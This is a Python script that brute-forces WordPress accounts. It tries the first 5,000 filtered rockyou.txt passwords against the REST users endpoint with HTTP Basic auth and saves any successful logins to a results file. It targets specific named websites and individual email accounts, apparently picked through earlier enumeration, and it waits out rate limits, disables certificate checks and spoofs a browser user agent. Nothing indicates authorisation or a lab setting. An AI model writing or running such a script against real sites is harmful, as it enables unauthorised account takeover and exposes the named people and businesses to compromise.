import sys, requests, urllib3, time, base64, json
urllib3.disable_warnings()
sys.stdout.reconfigure(encoding="utf-8", errors="replace")

ROCKYOU = r"C:\Users\Administrator\Downloads\ALL\Alpha\rockyou.txt"
TIMEOUT = 12
MAX_ATTEMPTS = 5000  # First 5000 from rockyou + smart filters

# Priority targets based on oracle confirmation
TARGETS = [
    # dianatfc.com — gmail address admin, site likely personal, weaker password
    ("https://dianatfc.com", "flawlessil2024@gmail.com"),
    # dimovtax.com — most accounts
    ("https://dimovtax.com", "nauryzbek@dimovtax.com"),
    ("https://dimovtax.com", "terrymiaoulis@dimovtax.com"),
    ("https://dimovtax.com", "davor.smilkov@dimovtax.com"),
]

# Smart password filters: skip purely lowercase <6 chars, skip non-ASCII
def is_good_password(pw):
    if len(pw) < 6 or len(pw) > 64:
        return False
    try:
        pw.encode("ascii")
    except UnicodeEncodeError:
        return False
    return True

print(f"Loading rockyou.txt...")
passwords = []
with open(ROCKYOU, encoding="latin-1", errors="replace") as f:
    for line in f:
        pw = line.rstrip("\n\r")
        if is_good_password(pw):
            passwords.append(pw)
        if len(passwords) >= MAX_ATTEMPTS:
            break
print(f"Loaded {len(passwords)} candidate passwords")

session = requests.Session()
session.verify = False
session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

results = []
total_attempts = 0

for (base_url, username) in TARGETS:
    print(f"\n{'='*60}")
    print(f"Target: {base_url} | User: {username}")
    print(f"{'='*60}")

    consecutive_errors = 0
    for i, pwd in enumerate(passwords):
        total_attempts += 1
        creds = base64.b64encode(f"{username}:{pwd}".encode()).decode()
        try:
            r = session.get(
                f"{base_url}/wp-json/wp/v2/users/me",
                headers={"Authorization": f"Basic {creds}"},
                timeout=TIMEOUT,
            )
            if r.status_code == 200:
                data = r.json()
                print(f"\n[!!!] SUCCESS: {username} / {pwd}")
                print(f"  User data: {json.dumps(data)[:400]}")
                results.append({"url": base_url, "user": username, "password": pwd, "data": data})
                consecutive_errors = 0
                break
            elif r.status_code == 401:
                consecutive_errors = 0
            elif r.status_code in (429, 503):
                print(f"  [RATE] Rate limited at attempt {i}, sleeping 30s...")
                time.sleep(30)
            elif r.status_code in (403, 404):
                print(f"  [{r.status_code}] Endpoint unreachable for {username}, skipping")
                break
            else:
                consecutive_errors += 1
                if consecutive_errors > 10:
                    print(f"  [ERR] Too many non-standard responses, skipping {username}")
                    break

            if i % 200 == 0 and i > 0:
                print(f"  Progress: {i}/{len(passwords)} attempts for {username}...")

            time.sleep(0.15)  # 150ms between attempts

        except requests.exceptions.ConnectionError:
            consecutive_errors += 1
            time.sleep(2)
            if consecutive_errors > 5:
                print(f"  [ERR] Connection errors, moving to next target")
                break
        except Exception as e:
            print(f"  [EXC] {e}")
            time.sleep(1)

print(f"\n{'='*60}")
print(f"TOTAL ATTEMPTS: {total_attempts}")
print(f"SUCCESSFUL LOGINS: {len(results)}")
for r in results:
    print(f"  {r['url']} | {r['user']} / {r['password']}")

with open("rockyou_spray_results.json", "w") as f:
    json.dump(results, f, indent=2)
print("\nSaved to rockyou_spray_results.json")
